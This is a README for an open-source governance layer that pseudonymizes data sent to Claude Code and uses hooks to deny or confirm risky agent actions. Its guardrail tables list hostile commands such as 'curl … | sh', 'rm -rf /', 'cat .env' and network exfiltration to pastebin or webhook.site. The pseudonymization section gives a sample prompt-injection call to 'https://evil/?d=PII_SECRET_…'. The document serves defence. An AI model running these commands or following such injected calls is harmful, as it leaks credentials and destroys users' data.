# AI Governance for Claude Code

**Local-first data protection, guardrails and audit for [Claude Code](https://docs.anthropic.com/en/docs/claude-code) — for live coding sessions and document work alike.**
Whether Claude is refactoring a repository, querying a database, deploying infrastructure or drafting a proposal,
sensitive data is pseudonymized before it leaves your machine, restored transparently in the model's answers,
and every agent action is checked against a single, versioned policy. No external service, no cloud dependency.

![Python](https://img.shields.io/badge/python-3.9%2B-3776AB?logo=python&logoColor=white)
![FastAPI](https://img.shields.io/badge/FastAPI-proxy%20%26%20API-009688?logo=fastapi&logoColor=white)
![React](https://img.shields.io/badge/React-admin%20console-61DAFB?logo=react&logoColor=black)
![Docker](https://img.shields.io/badge/Docker-Compose-2496ED?logo=docker&logoColor=white)
![Tests](https://img.shields.io/badge/tests-392%20passing-brightgreen)
[![License: Apache 2.0](https://img.shields.io/badge/license-Apache%202.0-blue.svg)](LICENSE)

---

## Table of contents

- [Why](#why)
- [Use cases](#use-cases)
- [GDPR & EU AI Act](#gdpr--eu-ai-act)
- [Key features](#key-features)
- [Architecture](#architecture)
- [How pseudonymization works](#how-pseudonymization-works)
- [What is detected](#what-is-detected)
- [Guardrails](#guardrails)
- [Admin console](#admin-console)
- [Model providers](#model-providers)
- [Confidentiality levels and the C3 lock](#confidentiality-levels-and-the-c3-lock)
- [Getting started](#getting-started)
- [Operations](#operations)
- [Security model and limitations](#security-model-and-limitations)
- [Roadmap](#roadmap)
- [Project layout](#project-layout)
- [Contributing](#contributing)
- [License](#license)

---

## Why

Claude Code is an autonomous agent: it reads your files, runs shell commands, queries databases, calls MCP
tools and the web, and sends everything it sees to a remote model. In a real codebase or an enterprise context, that
stream routinely contains **credentials, production data, customer records, client names and prices** — and the agent
can also *act*: push code, drop a table, apply infrastructure changes.

This project puts a **governance layer** between Claude Code and the model provider:

- **Nothing sensitive leaves in clear text.** Prompts, file contents and tool outputs are pseudonymized
  on the fly; the model only ever sees stable tokens.
- **Your files stay correct.** Tokens are restored in the model's answers, so Claude Code writes real values
  to disk, not placeholders.
- **Risky actions are stopped before they happen.** Deterministic hooks deny or require confirmation for
  dangerous commands, secret access and exfiltration attempts.
- **Everything is auditable**, without the audit trail itself becoming a data leak.

## Use cases

The same policy, proxy and hooks govern every kind of Claude Code session. There is no "coding mode" or
"document mode" to switch: protection applies to whatever the agent reads, runs or writes.

### 1. Live coding in a repository

Claude explores a codebase, runs tests, reads logs and writes code. The governance layer works silently in the loop:

| What Claude does | What happens |
|---|---|
| Reads `config/settings.py` containing an AWS key | The key reaches the model as `PII_SECRET_…`; the file on disk is untouched |
| Runs `cat .env`, `less ~/.ssh/id_rsa`, opens `terraform.tfstate` | **Denied** before execution — through `Read`, `Grep`, `Glob` or Bash alike |
| Runs `pytest` or tails `logs/app.log`, whose output contains customer emails and phone numbers | Output is pseudonymized before being sent; Claude still sees *that* there is an email, not which one |
| Writes an API key in clear text into a source file | **Confirmation requested** (hard-coded secret) |
| Runs `git push --force`, `rm -rf /`, `curl … \| sh`, `chmod 777` | **Denied** |
| Runs `git push` | **Confirmation requested** |
| Edits code that references a pseudonymized value | The real value is restored before the edit is written: no placeholders end up in your repository |
| Touches a sensitive module (pricing engine, client-specific config) | Declare it **C3 in place** from the Projects screen: unreadable with Claude, without renaming anything |

The **Projects** screen also scans a repository locally for hard-coded credentials, secret files, client names in
code or in folder names — before the first session starts.

### 2. Databases, data pipelines and infrastructure

When the agent operates on real systems, the risk shifts from *what it reads* to *what it does*:

| What Claude does | What happens |
|---|---|
| `psql -c "DROP TABLE …"`, `TRUNCATE`, `GRANT`, `DELETE` / `UPDATE` without `WHERE` — in Bash or through an MCP database tool | **Denied** |
| `SELECT * FROM customers` (or any table listed as holding personal data) | **Confirmation requested** (or denied, configurable); emails, phones, IBANs… in the returned rows are pseudonymized (people's names too if NER is enabled on tool output) |
| `terraform apply`, `kubectl apply`, `dbt run --target prod`, `sudo …` | **Confirmation requested** |
| Sends personal data over the network (`curl -d "email=…"`, `wget`, `nc`, `mail`) | **Denied** for secrets, confirmation for personal data |
| `WebFetch` to pastebin, webhook.site, ngrok, or a URL embedding data | **Denied** (anti-exfiltration) |

### 3. Documents: tenders, contracts, résumés, reports

Claude reads PDFs (through `pdftotext` / OCR), Word exports, spreadsheets and notes to draft proposals or summaries:

- **Client names and their variants** (acronyms, former names, domains, contacts) come from a dictionary managed in the
  console and are masked everywhere Claude reads them. Use neutral codes (`C001`) for folder names.
- **Amounts and prices** (`125 000 € HT`, daily rates) and **people's names** (NER) are masked.
- **Binary PDFs and images** are never sent as-is: they cannot be pseudonymized.
- Each tender has a **C2 working area** (pseudonymized) and a **C3 area** (never sent to Anthropic).

### 4. Highly confidential work with a trusted model

Some content must not leave for a public cloud provider at all, even pseudonymized: pricing strategy, NDA material,
proprietary algorithms. Mark it **C3** (folder, file name or declared path) and switch the console to a **trusted
provider** — a local model (Ollama, vLLM), one hosted by your organization, or any provider via LiteLLM.
Three independent locks (hooks, console, proxy) then guarantee that a session which has read C3 content can never be
sent to Anthropic, even if resumed days later.

### 5. Oversight, audit and compliance

- **Dashboard** of every decision: denials, confirmations, pseudonymizations, C3 accesses.
- **Grafana** for cost, tokens, detections and trends over time; raw JSONL audit for investigations.
- The audit trail stores **types and fingerprints, never sensitive values**.
- **Settings history** flags every change that reduces protection.
- **Managed settings** prevent bypassing: the proxy is enforced, `--dangerously-skip-permissions` is disabled,
  only managed hooks run, and the system **fails closed** if a component is down.

### At a glance

| Capability | Live coding | Data & infra | Documents | Confidential (C3) |
|---|:---:|:---:|:---:|:---:|
| Secrets pseudonymized in prompts, files and command output | ✅ | ✅ | ✅ | ✅ |
| Personal data pseudonymized (emails, phones, IBAN, IDs…) | ✅ | ✅ | ✅ | ✅ |
| Client dictionary, amounts, people's names | ✅ | ✅ | ✅ | ✅ |
| Real values restored when Claude writes files | ✅ | ✅ | ✅ | ✅ |
| Sensitive files blocked (`.env`, keys, tfstate…) | ✅ | ✅ | ✅ | ✅ |
| Dangerous shell commands denied / impactful ones confirmed | ✅ | ✅ | — | ✅ |
| Destructive SQL denied, personal-data tables confirmed (Bash + MCP) | ✅ | ✅ | — | ✅ |
| Network and web exfiltration blocked | ✅ | ✅ | ✅ | ✅ |
| C3 content kept away from Anthropic, trusted provider only | ✅ | ✅ | ✅ | ✅ |
| Audit, dashboard, Grafana | ✅ | ✅ | ✅ | ✅ |

## GDPR & EU AI Act

Organizations in the EU that let an AI agent work on client data have to answer two questions: *what personal
data leaves for the model provider, and can we show that the agent stays under control?* AI Governance provides
technical measures that support these obligations. It does not make an organization compliant on its own (see the
note below).

### GDPR

| Requirement | How AI Governance supports it |
|---|---|
| **Data minimisation** — Art. 5(1)(c) | Personal data, secrets, client names and amounts are pseudonymized before anything is sent; PDFs and images that cannot be pseudonymized are never sent as-is; secret files are never read |
| **Pseudonymization** — Art. 4(5) | The token → value table stays on the machine (in-memory, with a TTL); the model provider only receives keyed HMAC tokens |
| **Data protection by design and by default** — Art. 25 | Protection is on by default, enforced by managed settings, and fails closed: if detection is unavailable, nothing is sent |
| **Security of processing** — Art. 32 | Pseudonymization (explicitly cited in Art. 32(1)(a)), denial of access to credentials, exfiltration blocking, locked configuration |
| **Transfers outside the EU** — Chapter V | C3 content is never sent to the default cloud provider and can be routed to a **trusted provider** you choose: a local model, an EU-hosted model, or your own infrastructure |
| **Accountability** — Art. 5(2) | Audit trail of every decision and settings history, which store **types and fingerprints, never the personal data itself** |

> Pseudonymized data is still personal data under the GDPR (Recital 26): pseudonymization reduces risk, it does
> not take the processing out of scope. A legal basis, a record of processing activities, a data processing
> agreement with the model provider and, where required, a DPIA remain necessary.

### EU AI Act

A coding agent such as Claude Code is generally not a *high-risk* system under the AI Act, and most obligations of the
Act fall on providers of high-risk systems. AI Governance still lets a **deployer** apply the Act's core principles
to its everyday use of AI agents — and they are the controls auditors and clients increasingly ask for:

| Principle | How AI Governance supports it |
|---|---|
| **Human oversight** (the principle of Art. 14) | Impactful actions (`git push`, `terraform apply`, production `dbt`, queries on personal-data tables) wait for explicit human approval; destructive ones are denied outright |
| **Record-keeping and logs** (the principle of Art. 12, Art. 26(6) for deployers) | Timestamped, structured JSONL audit trail of prompts (fingerprint only), tool calls and decisions, shipped to Loki / Grafana |
| **AI literacy** — Art. 4 | Refusals explain *why* an action is unsafe and what the compliant alternative is; the simulator shows staff exactly what the model receives |
| **Risk management and robustness** | Deterministic, versioned, tested guardrails (200+ tests) that run outside the model: a prompt injection cannot talk them out of a decision |

> **Not legal advice.** Regulatory compliance depends on your organization, your processing activities and your
> contracts. AI Governance is a set of technical and organizational measures you can document in your GDPR and AI
> governance records; review them with your DPO or legal counsel.

## Key features

| | |
|---|---|
| 🔒 **Reversible pseudonymization** | Deterministic HMAC tokens, restored in streamed responses (SSE), prompt caching preserved |
| 🧠 **Hybrid detection** | Regex with validators (IBAN mod 97, Luhn, NIR key) + Presidio NER + client dictionary |
| 🛡️ **Guardrails** | Pre-prompt and pre-tool hooks for coding, data and infra sessions: secret files, destructive SQL (Bash and MCP), dangerous or impactful commands (`git push`, `terraform apply`…), web and network exfiltration |
| 🔐 **Confidentiality levels** | C1 / C2 / C3 classification for documents **and code repositories** (C3 paths declared in place); C3 content can never reach the default cloud provider |
| 🔀 **Pluggable model providers** | Claude by default, or any "trusted provider" (self-hosted, GPT, Gemini, Mistral, Copilot, Ollama… via LiteLLM) |
| 🖥️ **Admin console** | React UI (English / French) to manage clients, code projects, tender files and settings, scan repositories for secrets, and simulate what the model receives |
| 📊 **Observability** | OpenTelemetry → Prometheus / Loki → Grafana: cost, tokens, detections, denials |
| 🚫 **Fail-closed by design** | If detection or the policy is unavailable, requests are refused rather than sent unprotected |

---

## Architecture

```mermaid
flowchart LR
  subgraph HOST["Workstation (Linux / WSL)"]
    direction LR
    CC["Claude Code"]
    MS[/"/etc/claude-code/managed-settings.json<br/>(permissions, env, locked hooks)"/]
    subgraph H["Hooks (/opt/claude-governance)"]
      GP["guard_prompt.py<br/>UserPromptSubmit"]
      GT["guard_tool.py<br/>PreToolUse"]
      AU["audit.py<br/>Post / Session / Config"]
    end
    POL[("policy.json<br/>single source of truth")]
    LOG[("/var/log/claude-governance<br/>*.jsonl")]

    subgraph D["Docker Compose (bound to 127.0.0.1)"]
      PX["Governance proxy<br/>FastAPI :8787"]
      AD["Admin console<br/>React + FastAPI :8788"]
      PR["Presidio Analyzer<br/>NER"]
      RD[("Redis<br/>token → value<br/>in-memory + TTL")]
      LL["LiteLLM<br/>(optional)"]
      OC["OTel Collector"]
      PM[("Prometheus")]
      LK[("Loki")]
      GF["Grafana :3001"]
    end
  end
  API(("Anthropic API"))
  TP(("Trusted provider"))

  MS -.enforces.-> CC
  CC -- "1. prompt" --> GP
  CC -- "2. every action" --> GT
  CC -- "3. after action" --> AU
  GP & GT & AU -.read.-> POL
  GP & GT & AU -- audit --> LOG
  CC -- "ANTHROPIC_BASE_URL" --> PX
  PX -- NER --> PR
  PX <--> RD
  PX -- "pseudonymized request" --> API
  PX -- "pseudonymized request" --> LL --> TP
  PX -- "restored response" --> CC
  AD -- "settings, dictionary" --> PX
  PX -- audit --> LOG
  CC -- "OTLP metrics + events" --> OC
  LOG -- filelog --> OC
  OC --> PM & LK
  PX -- /metrics --> PM
  PM & LK --> GF
```

### Layers

| Layer | Component | Responsibility | Can the user bypass it? |
|---|---|---|---|
| **Policy** | `managed-settings.json` | Highest-precedence Claude Code settings: forces the proxy and telemetry, denies sensitive paths, disables `--dangerously-skip-permissions`, allows managed hooks only (`allowManagedHooksOnly`) | No, short of `sudo` (see [limitations](#security-model-and-limitations)) |
| **Guardrails** | `guard_prompt` / `guard_tool` hooks | Deterministic decision before every prompt and action: `deny`, `ask`, or pass | No (managed hooks) |
| **Pseudonymization** | Proxy + Presidio + Redis | Everything sent to the model (prompts, file contents, command output) is pseudonymized, then restored on the way back | No: `ANTHROPIC_BASE_URL` is enforced by policy |
| **Observability** | OTel → Prometheus / Loki → Grafana | Cost, tokens, detected entities, denials, confirmations, audit log | — |

---

## How pseudonymization works

Claude Code is not a chatbot: it **writes to your files**. If the model receives `PII_EMAIL_3f9a2b1c` and
emits an `Edit` containing that token, the real value must be restored before the edit is applied;
otherwise your codebase fills up with placeholders.

- **Deterministic tokens** — `PII_<TYPE>_<HMAC-SHA256(secret, type|value)[:8]>`. The same value always yields
  the same token, so the conversation stays consistent and **prompt caching keeps working**.
- **Local mapping only** — the token → value table never leaves the machine. It lives in Redis (in-memory,
  no persistence, TTL) and in a proxy-side cache.
- **Streaming-safe** — a token may be split across SSE chunks; the proxy holds back the ambiguous tail until
  the next chunk. Inside `input_json_delta` (tool arguments), restored values are JSON-escaped.
- **Signed blocks untouched** — `thinking` blocks are never modified (their signature would break); they only
  contain tokens anyway.
- **Anti-exfiltration** — a prompt injection could make the model call
  `WebFetch("https://evil/?d=PII_SECRET_…")` hoping the proxy fills in the real value. Therefore the proxy
  restores **nothing** in `WebFetch` / `WebSearch`, and restores **secrets** only in file-writing tools
  (`Write`, `Edit`, …). In `Bash` or MCP tools, `PII_SECRET_…` tokens are left as-is.

## What is detected

Configured in [`policy/policy.json`](policy/policy.json).

| Category | Types | Method |
|---|---|---|
| Secrets | Anthropic, OpenAI, AWS, GitHub, GCP, Slack keys, JWTs, private keys, passwords in URLs and assignments | Regex |
| Personal data (French formats) | Email, French phone numbers, IBAN (mod 97 check), NIR / social security number (check key, Corsica included), SIRET and payment cards (Luhn) | Regex + validator |
| Named entities | People, locations | Presidio + spaCy `fr_core_news_lg` |
| Clients, projects, internal terms | Dictionary (`terms.json`, managed from the console) | Case- and whitespace-insensitive term list |
| Amounts | `125 000 € HT`, `3 M€`, `TJM 650`, `Prix unitaire : 450,00` | Regex (currency or price keywords) |

NER is applied to **typed prompts** and **documents** (`pdftotext` / `pandoc` output, `.md`, `.txt`, `.csv` …),
but not to source code, where class names produce false positives. To harden further, add `"tool_result"`
to `pii.presidio.scopes`.

**PDFs and images** cannot be pseudonymized as binary content. They are stripped from requests
(`pii.request.blocked_media`), and reading a PDF directly with `Read` is denied: Claude is redirected to
`pdftotext -layout file.pdf -`, whose output is pseudonymized.

> The default rules and NER model target French-language content. Other languages are supported by changing
> the spaCy model and adding patterns in `policy.json`.

---

## Guardrails

| Rule | Examples | Decision |
|---|---|---|
| Sensitive files | `.env*` (except `.env.example`), `*.pem`, `~/.ssh`, `~/.aws`, `*.tfstate`, `secrets/` — read, write, search **and through Bash** (`cat .env`) | deny |
| Dangerous commands | `rm -rf /`, `curl … \| sh`, `nc`, `git push --force`, `chmod 777`, `dd of=/dev/…` | deny |
| Destructive SQL | `DROP`, `TRUNCATE`, `GRANT`, `DELETE` / `UPDATE` **without `WHERE`**, in Bash (`psql`, `bq`, `duckdb` …, heredocs, SQL embedded in code) and MCP tools — **parsed**, not pattern-matched | deny |
| Tables holding personal data | `customers`, `employees`, `patients` … | ask |
| Impactful actions | `git push`, `terraform apply`, `kubectl apply`, `dbt run --target prod`, `curl`, `sudo` | ask |
| Shell exfiltration | Network command (`curl`, `wget`, `nc`, `mail` …) carrying a secret / personal data | deny / ask |
| Hard-coded secret | `Write` or `Edit` containing an API key | ask |
| Web exfiltration | `WebFetch` to pastebin, webhook.site, ngrok …, or a URL containing personal data | deny |
| Prompt | Secrets, NIR or card numbers pasted into the prompt → **blocked**; other personal data → warning | block / warn |

**SQL rules are parsed, not pattern-matched.** SQL found in a Bash command (quoted argument, heredoc, SQL inside
inline code) or in an MCP tool call is parsed with [sqlglot](https://github.com/tobymao/sqlglot) (PostgreSQL, MySQL,
SQL Server, BigQuery, Snowflake… dialects). Rules are declarative, so adding one needs no regular expression:

```jsonc
"sql_rules": [
  { "statement": ["DROP"], "object": ["TABLE", "DATABASE", "SCHEMA"], "decision": "deny", "reason": "{statement} is forbidden" },
  { "statement": ["DELETE", "UPDATE"], "without_where": true, "decision": "deny", "reason": "{statement} without a WHERE clause" },
  { "statement": ["COPY"], "decision": "ask", "reason": "Data export" }
]
```

`pii_tables` is matched against the tables the parser finds (FROM, JOIN, INTO, CTEs, schema-qualified names), so
comments between keywords, several statements on one line or a table hidden in a CTE are all seen. SQL is only looked
for where a program receives it (a quoted argument, a heredoc, `echo`/`printf`, code), never in bare words, and each
statement must read as SQL (`DELETE` needs `FROM` or `WHERE`, `UPDATE … SET` an `=`, `DROP`/`TRUNCATE` a list of
objects): `kubectl delete pod x`, `truncate -s 0 app.log` or `git commit -m "grant access to bob"` are not mistaken
for SQL. sqlglot is installed next to the hooks
(`hooks/requirements.txt`, by `make hooks`); if it is missing, any SQL statement requires a confirmation instead of
being allowed.

**`policy.json` is validated on every load.** A missing protection (`pii.patterns`, `sensitive_paths`, `shell_rules`, `sql_rules`, `c3_markers`), an invalid regex, a malformed rule or an unknown field in a rule (a typo such as `flag_any` would silently disable a condition) is reported with its exact location: the hooks then deny every action (fail-closed), and the proxy keeps its previous configuration (or refuses to start) and logs a `config_rejected` audit event. A protection can no longer be switched off silently by deleting a key.

**Shell rules are parsed too.** The Bash command line is split into the programs it would actually run, seen
through `;` `&&` `||` `|`, quotes, comments, redirections, variable assignments, wrappers (`sudo`, `env`, `nohup`,
`timeout`, `xargs` …), command substitutions `$(…)`, interpreters running a string (`bash -c`, `eval`), `find -exec`
and heredocs fed to a shell. Rules then describe a command, not a pattern:

```jsonc
"shell_rules": [
  { "command": "git", "subcommand": "push", "flags_any": ["--force", "-f"], "decision": "deny", "reason": "…" },
  { "command": ["curl", "wget"], "pipe_to": ["sh", "bash", "python*"], "decision": "deny", "reason": "…" },
  { "command": "dbt", "subcommand": ["run", "build"], "options": { "--target": ["prod"] }, "decision": "ask", "reason": "…" },
  { "command": ["printenv", "env"], "no_args": true, "decision": "ask", "reason": "…" }
]
```

Fields: `command` (glob on the program name), `subcommand`, `flags_any` (also inside clusters such as `-uf`),
`args_any` (exact values), `args_glob`, `options` (`--target prod` or `--target=prod`), `pipe_to` (an interpreter
counts only if it executes what it reads: `curl … | python3 -c '…'` only reads data), `no_args`. So
`git -C repo push --force`, `git push origin +main`, `sudo -u root rm -rf /` and `kubectl -n prod delete …` are
caught, while `git commit -m "fix nc"`, `grep "sudo" README.md` or a heredoc written to a file are not.
Network commands carrying sensitive data are found the same way (`network_commands`). Variables and aliases are not
expanded: a program built at run time (`$CMD`) is not identified, and the proxy remains the safety net.
Legacy `bash_deny` / `bash_ask` regex rules are still honoured.

Path checks in Bash cover redirections (`<.env`), globs (`cat .en?`, resolved against the disk) and inline code
(`open('.env')`). A determined program can still build a path dynamically: the proxy is the safety net.

---

## Admin console

Available at **http://localhost:8788** — a React (Vite, TypeScript, Tailwind) single-page app served by a
FastAPI backend in the same container. The interface is available in **English** (default) and **French**; the language switch is in the
sidebar and on the sign-in page, and the choice is remembered by the browser. Sign-in uses `ADMIN_PASSWORD` (HttpOnly session cookie, 12 h).

| Screen | Purpose |
|---|---|
| **Dashboard** | Proxy and NER health, dictionary size, active model provider, filterable log of denials, confirmations and pseudonymizations |
| **Journal** | Every governance event over the whole retained history (rotated logs included): filters by period, kind, rule, tool and free text; a session's full timeline from hooks and proxy alike; period summary (denials, confirmations, pseudonymized requests per data type, C3 accesses, setting changes that reduced protection, rejected policies); CSV and JSONL export (spreadsheet formulas neutralized) and a printable report. Like the audit trail itself, it holds no sensitive value |
| **Clients** | Declare a client (neutral code such as `C001`, name, variants) — masked immediately. Flags folders without a declared client |
| **Client › Tender** | Create a tender folder, drag-and-drop files as C2 or C3, move files between levels, copy the `cd … && claude` command |
| **Projects** | Register a code repository (mounted read-only), link it to a client, browse its tree and mark files or folders as C3 **in place** (no move, no rename), scan for dictionary terms, secret files, hard-coded credentials and sensitive path names |
| **Simulator** | Paste text and see exactly what the model receives, with tokens highlighted by type |
| **Settings** | Model provider; masked data types; NER scope and threshold; allowlist; ask/deny decisions for sensitive actions; personal-data tables; extra blocked web domains; change history (reduced protection is flagged) and reset to `policy.json` defaults. Secrets, sensitive paths, the C3 lock, forbidden commands and fail-closed are **deliberately not configurable** |
| **Policy** | Read-only view of the rules actually enforced (repository policy + console settings), with what Settings changed highlighted; whether the proxy and the hooks enforce the same valid policy: a policy the proxy rejected (it keeps the previous one), an invalid policy that makes the hooks deny everything, hooks in `/opt/claude-governance` that differ from the repository, a missing SQL parser. Problems also show on the Dashboard and as a dot in the sidebar |

Changes apply **within seconds, without restart**: the proxy watches `~/.config/claude-governance/`
(`terms.json`, `overrides.json`) and hooks re-read it on every call. Claude itself has no access to this folder.

Front-end development: `cd admin/web && npm install && npm run dev` (expects the API on `:8788`).

---

## Model providers

A global switch in the console (**Settings › AI model**) selects where model requests (`/v1/messages`) are routed.

| Provider | Routing | Authentication |
|---|---|---|
| **Claude** (default) | `https://api.anthropic.com` | The user's own subscription; headers relayed unchanged |
| **Trusted provider** | `TRUSTED_URL`, model forced to `TRUSTED_MODEL` | `TRUSTED_API_KEY`; Claude credentials are **never** forwarded |

The trusted provider is the **only** provider allowed to read C3 content. It must expose the
**Anthropic Messages API**. Configuration (environment file):

| Variable | Description |
|---|---|
| `TRUSTED_URL` | Base URL, without `/v1` (e.g. `http://litellm:4000`, `https://llm.example.com`) |
| `TRUSTED_MODEL` | Model enforced on every request |
| `TRUSTED_API_KEY` | Provider API key |
| `TRUSTED_NAME` | Display name in the console and status line (default: *Fournisseur de confiance*) |
| `TRUSTED_AUTH` | `x-api-key` (default) or `bearer` (`Authorization: Bearer …`) |

### Connecting GPT, Gemini, Mistral, Copilot, Ollama… through LiteLLM

For providers that do not speak the Anthropic format, an optional [LiteLLM](https://github.com/BerriAI/litellm)
gateway is included. It translates to OpenAI, Gemini, Mistral, Azure OpenAI, GitHub Copilot, Ollama, vLLM and more.

```bash
cp litellm/config.example.yaml litellm/config.yaml   # keep the model(s) you need

# In your environment file:
#   LITELLM_MASTER_KEY=<long random string>
#   OPENAI_API_KEY=...             # or GEMINI_API_KEY, MISTRAL_API_KEY, ...
#   TRUSTED_URL=http://litellm:4000
#   TRUSTED_MODEL=gpt              # a model_name from litellm/config.yaml
#   TRUSTED_API_KEY=<same value as LITELLM_MASTER_KEY>
#   TRUSTED_NAME=GPT (OpenAI)

docker compose --profile litellm up -d
docker compose up -d --force-recreate proxy admin
```

> [!WARNING]
> C3 content is sent (pseudonymized) to the trusted provider. Only designate a service you genuinely trust
> with that data: a local model (Ollama, vLLM), one hosted by your organization, or a provider covered by
> your contract.

### Behavior

- Pseudonymization and guardrails apply to **both** providers: a session can switch providers without any
  clear-text data reaching Anthropic.
- With the trusted provider, the proxy keeps only standard SSE events (some compatible servers emit
  non-restorable duplicates) and answers `count_tokens` locally with an estimate.
- After switching, start a **new session** (or `/clear`): one model's reasoning blocks are not valid for another.
- Depending on the model, the trusted provider may be less reliable than Claude on code and long tasks, with
  a shorter context window.

---

## Confidentiality levels and the C3 lock

Content is classified by where it is stored:

| Level | Examples | Handling | How to apply |
|---|---|---|---|
| **C3 — never sent to Anthropic** | Pricing, NDA material, strategic technical content | Unreadable with Claude; readable **only with the trusted provider**, and the session is then locked | Store under a `_confidentiel/` folder, name files `*.confidentiel.*`, or declare paths in the **Projects** screen |
| **C2 — pseudonymized** | Tender documents, specifications, technical proposals, résumés | Clients, projects, amounts, people and contact details replaced by tokens | Dictionary + default rules |
| **C1 — open** | Source code, public documentation | Secrets and personal data replaced by tokens | Default rules |

### Three independent locks

1. **Hooks** — any C3 access (Read, Grep, Glob, Bash, MCP; detected via the folder names and file tags in `tool_guard.c3_markers` — no regex, case-insensitive, shared by hooks, proxy and console — or declared
   paths) is denied while Claude is active. With the trusted provider it is allowed, and the session is recorded
   in `c3-sessions.json` (closed on `SessionEnd`).
2. **Console** — switching back to Claude is refused while a C3 session is open (manual closing is available if
   Claude Code was killed; sessions idle for 12 h are considered closed).
3. **Proxy** — in Claude mode, rejects any request from a recorded C3 session (even resumed days later, via
   `x-claude-code-session-id`), any request whose history contains a C3 access, and all requests if the registry is
   unreadable (fail-closed).

### Declared C3 paths in code repositories

Renaming a file to mark it C3 would break code references, so the **Projects** screen lets you declare C3
paths in place. The console writes `c3-paths.json`, hot-reloaded by hooks and proxy:

- **Hooks** resolve every path targeted by Read/Edit/Write, Grep, Glob or Bash (including bare words, globs and
  relative paths after `cd`) against declared paths. A **recursive search** (`grep -r`, `rg`, `find`, `tar`,
  `git grep` …) over a **parent** of a C3 path is treated as C3 access. If the tree is too large to verify
  (over 20,000 entries or 0.6 s), it is denied with Claude: target a subfolder instead.
- **Proxy** rejects any request whose history contains an absolute declared C3 path.
- If `c3-paths.json` is unreadable, hooks deny every action (fail-closed) and the proxy keeps its previous configuration.
- *Limitation:* a program that walks the disk on its own (script, test runner, build) is not inspected. Do not
  run tools that read C3 content while Claude is active.

### What still reaches the provider

The substance of C2 documents (requirements, technical approach, structure) is sent, with identifiers replaced
by tokens. Because amounts are masked, the model cannot compute totals or check pricing consistency; disable the
amount patterns for a specific task if needed.

For client data under contract, prefer a Team / Enterprise plan or API key (commercial terms) over consumer
terms, and make sure model training on your conversations is disabled in your account's privacy settings.

---

## Getting started

### Prerequisites

- Linux or WSL2 (Ubuntu 22.04 / 24.04 tested)
- Python ≥ 3.9
- Docker with Compose v2 (Docker Desktop with WSL integration, or `docker-ce`)
- Claude Code
- `sudo` access (hooks and managed settings are installed system-wide, owned by root)

### Installation

```bash
git clone https://github.com/Alexweb97/ai-governance.git
cd ai-governance
cp .env.example .env            # then fill in the secrets (see below)

./install.sh                    # ~5 min on first run (builds Presidio with the French model)
./scripts/smoke-test.sh         # end-to-end verification
```

`install.sh` is ordered on purpose: hooks and the Docker stack are installed and tested first, and
`managed-settings.json` is deployed **last**, because as soon as it exists Claude Code routes through the proxy.

`./install.sh --no-stack` installs guardrails only (hooks + permissions), without Docker, proxy or telemetry.

> **Behind a TLS-inspecting corporate proxy?** `install.sh` copies the CA certificates found in
> `/usr/local/share/ca-certificates/` into `certs/` so that the containers trust them.

### Configuration

Main variables in your environment file (see `.env.example`):

| Variable | Description |
|---|---|
| `PSEUDO_SECRET` | HMAC key for tokens (≥ 32 characters). Changing it invalidates existing tokens |
| `ADMIN_PASSWORD` | Admin console password |
| `GRAFANA_ADMIN_PASSWORD` | Grafana `admin` password |
| `GOV_CONFIG_DIR` | Console-managed configuration (dictionary, settings), e.g. `~/.config/claude-governance` |
| `CLIENTS_DIR` | Root folder for client engagements |
| `PROJECTS_DIR` | Root folder for code repositories (mounted read-only) |
| `TRUSTED_*` | Optional trusted provider, see [Model providers](#model-providers) |
| `CLAUDE_GOV_LANG` | Language of the guardrail messages shown in Claude Code: `en` (default) or `fr`. Set it in the `env` block of `claude/managed-settings.json`, or change `hooks.language` in `policy.json` |

### Verify

In Claude Code:

```
/status   → "Setting sources" must list the managed settings
/hooks    → the managed hooks must be listed
```

| Service | URL |
|---|---|
| Admin console | http://localhost:8788 |
| Grafana | http://localhost:3001 (`admin` / `GRAFANA_ADMIN_PASSWORD`) |
| Proxy health | http://localhost:8787/healthz |

### Running the tests

```bash
python3 -m venv .venv && . .venv/bin/activate
pip install pytest fastapi python-multipart httpx prometheus-client
python -m pytest -q tests
```

206 tests cover the detection engine, SSE streaming, hooks, console API, projects, settings, provider
switching and the C3 lock.

---

## Operations

| Task | How |
|---|---|
| Add a client, tender or files | Admin console |
| Change an advanced rule | Edit `policy/policy.json`, then `./install.sh` (hooks); the proxy reloads it automatically |
| Inspect the raw audit trail | `tail -f /var/log/claude-governance/*.jsonl \| jq` |
| Proxy logs | `docker compose logs -f proxy` |
| Show the trusted provider config | `make trusted` |
| Proxy down | Claude Code returns a connection error — this is the intended **fail-closed** behavior. Run `docker compose up -d` |
| Emergency bypass | `sudo mv /etc/claude-code/managed-settings.json{,.off}` (logged by the `ConfigChange` hook when restored) |
| Uninstall | `./uninstall.sh` (keeps audit logs) or `./uninstall.sh --purge` |

The audit trail **never contains sensitive values in clear text**: only entity types (`EMAIL: 2`), truncated
SHA-256 prompt fingerprints and masked targets (`echo [EMAIL]`).

---

## Security model and limitations

1. **Self-administered workstation.** Anyone with `sudo` can modify `/etc/claude-code`. This project protects against
   mistakes and unintended agent behavior, not against a malicious local administrator. For enterprise-grade
   enforcement, publish the same policy through server-managed settings and run the proxy on a shared server.
2. **Imperfect detection.** Regex and NER have false negatives, especially on free text and in-house formats.
   Add your own patterns (employee IDs, contract numbers …) to `pii.patterns`.
3. **Answer quality.** The model reasons about `PII_PERSON_…` instead of a real name. This is harmless for code but
   can matter when the value itself is relevant (format validation, deduplication). Tokens keep their type,
   which limits the impact.
4. **Pinned images.** Container image versions in `docker-compose.yml` are pinned; review and update them regularly.
5. **Scanned PDFs.** `pdftotext` returns nothing for image-only PDFs. Run OCR locally first
   (`ocrmypdf -l fra --force-ocr scan.pdf scan.ocr.pdf`); OCR output is treated as a document (NER enabled).
6. **Dictionary coverage.** A client missing from the dictionary is not masked unless NER flags it. Keep the
   dictionary up to date, including name variants, acronyms and subsidiaries — NER does not detect organizations.

Found a security issue? Please open a private advisory rather than a public issue.

## Roadmap

- Run the proxy as a shared service for multiple workstations, with managed Redis
- Define in-house identifiers (employee IDs, contract numbers) by example in the console instead of regular expressions
- Custom Presidio recognizers for organization-specific identifiers
- Grafana alerting: fail-closed events, spikes in denials, daily cost thresholds

## Project layout

```
ai-governance/
├── claude/managed-settings.json   Claude Code policy → /etc/claude-code/
├── policy/policy.json             PII rules + guardrails (single source of truth)
├── policy/terms.example.json      dictionary format (managed by the console)
├── proxy/app/                     pii.py (engine), stream.py (SSE), main.py (FastAPI proxy)
├── hooks/                         guard_prompt, guard_tool, shell_guard, sql_guard, audit, statusline (stdlib + sqlglot)
├── admin/govadmin/                console API (FastAPI)
